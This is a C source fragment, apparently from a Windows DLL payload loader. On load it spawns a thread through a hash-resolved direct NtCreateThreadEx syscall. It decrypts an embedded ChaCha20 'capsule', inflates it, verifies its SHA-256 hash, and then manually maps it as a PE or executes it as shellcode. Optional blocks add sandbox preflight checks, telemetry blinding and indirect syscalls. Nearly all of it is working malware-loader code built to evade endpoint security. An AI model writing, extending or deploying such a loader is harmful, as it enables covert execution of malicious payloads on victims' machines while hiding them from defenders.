    orig = ss_le32(cap + capsule_off_orig);
    enclen = ss_le32(cap + capsule_off_enlen);
    if (capsize < capsule_header + (size_t)enclen) {
        ss_scrub_free(ctx, cap, capsize);
        return;
    }
    key = cap + capsule_off_key;
    nonce = cap + capsule_off_nonce;
    sha = cap + capsule_off_sha;
    ct = cap + capsule_header;
    dbg("capsule_ok");

    blob = (unsigned char*)ss_alloc(ctx, (size_t)enclen, PAGE_READWRITE);
    if (!blob) {
        ss_scrub_free(ctx, cap, capsize);
        return;
    }
    ss_memcpy(blob, ct, (size_t)enclen);
    chacha20_xor(key, nonce, blob, (size_t)enclen);

    plain = blob;
    plainlen = enclen;
    if (flags & 1u) {
        unsigned long dl = orig;
        unsigned long sl = enclen;
        out = (unsigned char*)ss_alloc(ctx, (size_t)orig, PAGE_READWRITE);
        if (!out) {
            ss_scrub_free(ctx, blob, (size_t)enclen);
            ss_scrub_free(ctx, cap, capsize);
            return;
        }
        if (puff(out, &dl, blob, &sl) != 0) {
            ss_scrub_free(ctx, blob, (size_t)enclen);
            ss_scrub_free(ctx, out, (size_t)orig);
            out = 0;
            ss_scrub_free(ctx, cap, capsize);
            return;
        }

        ss_scrub_free(ctx, blob, (size_t)enclen);
        blob = 0;
        plain = out;
        plainlen = dl;
    }

    dbgh("plain0", plain, 4);
    dbgh("p64", plain + 64, 4);
    dbgh("p256", plain + 256, 4);
    dbgh("shaexp", sha, 4);
    {
        unsigned int plv = (unsigned int)plainlen;
        dbgh("pllen", (unsigned char*)&plv, 4);
        (void)plv;
    }
    ss_sha_init(&s);
    ss_sha_update(&s, plain, plainlen);
    ss_sha_final(&s, digest);
    dbgh("dig", digest, 8);
    if (!ss_bytes_eq(digest, sha, 32)) {
        dbg("sha_fail");
        ss_scrub_free(ctx, cap, capsize);
        if (blob)
            ss_scrub_free(ctx, blob, (size_t)enclen);
        if (out)
            ss_scrub_free(ctx, out, (size_t)orig);
        return;
    }
    dbg("sha_ok");

    ss_scrub_free(ctx, cap, capsize);

#ifdef preflight

    if (ss_preflight(ctx)) {
        dbg("preflight_abort");
        if (blob)
            ss_scrub_free(ctx, blob, (size_t)enclen);
        if (out)
            ss_scrub_free(ctx, out, (size_t)orig);
        return;
    }
#endif

#ifdef telemetry

    ss_blind_telemetry(ctx);
#endif

    if (ss_is_pe(plain, plainlen)) {
        unsigned char* tmp = (unsigned char*)ss_alloc(ctx, plainlen, PAGE_READWRITE);
        dbg("pe_map");
        if (tmp) {
            ss_memcpy(tmp, plain, plainlen);
            ss_map_pe(ctx, tmp, plainlen);
            ss_scrub_free(ctx, tmp, plainlen);
        }
        if (blob)
            ss_scrub_free(ctx, blob, (size_t)enclen);
        if (out)
            ss_scrub_free(ctx, out, (size_t)orig);
        return;
    }

    dbg("shellcode_run");
    ss_exec_arg.ctx = ctx;
    ss_exec_arg.region = plain;
    ss_exec_arg.len = plainlen;
#ifdef launch

    if (ss_launch(ctx, (void*)ss_exec_region, &ss_exec_arg, 0) == 0)
        return;
#endif
    ss_exec_region(&ss_exec_arg);
}

static DWORD WINAPI ss_worker(LPVOID param) {
    ctx_t* ctx = (ctx_t*)param;
    ss_init_ctx(ctx);
    dbg(ctx->VirtualAlloc ? "va_ok" : "va_null");
    dbg(ctx->GetModuleHandleA ? "gmh_ok" : "gmh_null");
    ss_run(ctx);
    return 0;
}

static int ss_spawn_worker(ctx_t* ctx, void* fn, void* arg) {
    HANDLE h = 0;
    long st;

    if (!ssn_NtCreateThreadEx)
        ssn_NtCreateThreadEx = ss_syscall_number(ctx, g_h_ntcreatethreadex);
    if (!ssn_NtCreateThreadEx) {
        dbg("ssn_cte_null");
        return 1;
    }
    st = sl_NtCreateThreadEx(&h, 0x1FFFFF , 0, (HANDLE)-1 ,
                             fn, arg, 0x00000004 ,
                             0ULL, 0ULL, 0ULL, 0);
    if (!NT_SUCCESS(st) || !h) {
        dbg("cte_fail");
        return 1;
    }
    dbg("spawned");

    if (ctx->NtClose)
        ctx->NtClose(h);
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    static ctx_t ctx;
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        dbg("dllmain_enter");
        ctx.self = (PVOID)hModule;
        ss_seed = ((unsigned long long)(uintptr_t)&ctx) ^ ((unsigned long long)(uintptr_t)hModule << 17) ^
                  ((unsigned long long)g_sleep_ms) ^ 0x9E3779B97F4A7C15ULL;
        if (!ss_seed)
            ss_seed = 0x2545F4914F6CDD1DULL;

        ctx.ntdll = ss_find_module(&ctx, g_h_ntdll);
        dbg("dllmain");
        dbg(ctx.ntdll ? "ntdll_ok" : "ntdll_null");
#ifdef indirect

        ss_indirect_install(&ctx);
#endif
        ss_spawn_worker(&ctx, ss_worker, &ctx);
    }
    (void)hModule;
    return TRUE;
}
